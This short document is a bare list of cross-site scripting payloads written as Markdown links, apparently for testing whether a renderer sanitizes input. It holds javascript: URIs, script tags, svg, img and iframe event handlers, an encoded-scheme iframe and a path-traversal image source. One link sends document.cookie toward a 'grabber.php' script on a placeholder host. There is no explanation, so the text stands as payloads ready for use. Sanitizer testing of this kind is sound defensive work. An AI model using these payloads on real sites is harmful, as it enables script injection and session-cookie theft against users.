[</a></p>"<script>alert(document.domain)</script>](javascript:alert('xss'))
[</a></p>"<h1>Test</h1>](javascript:alert('xss'))

[</a></p><a href="https://www.test.com">Redirect</a>]()

[<svg/onload=alert()]()
[</a></p>"<svg/onload=alert()]()

[</a></p><img src="https://img-aws.ehowcdn.com/750x428p/cpi.studiod.com/www_ehow_com/i.ehow.com/images/a06/3a/be/study-compass-math-placement-test-800x800.jpg" onload="alert()">]()
[</a></p>"<img src="../../../../../../../../../../../../../../../../../../../../etc/passwd" onload=alert()>]()

[TestCookie](http://test/xss/grabber.php?cookie=alert(document.cookie))

[</a></p><iframe src=Javascript://%0aalert(document.domain)></iframe>]()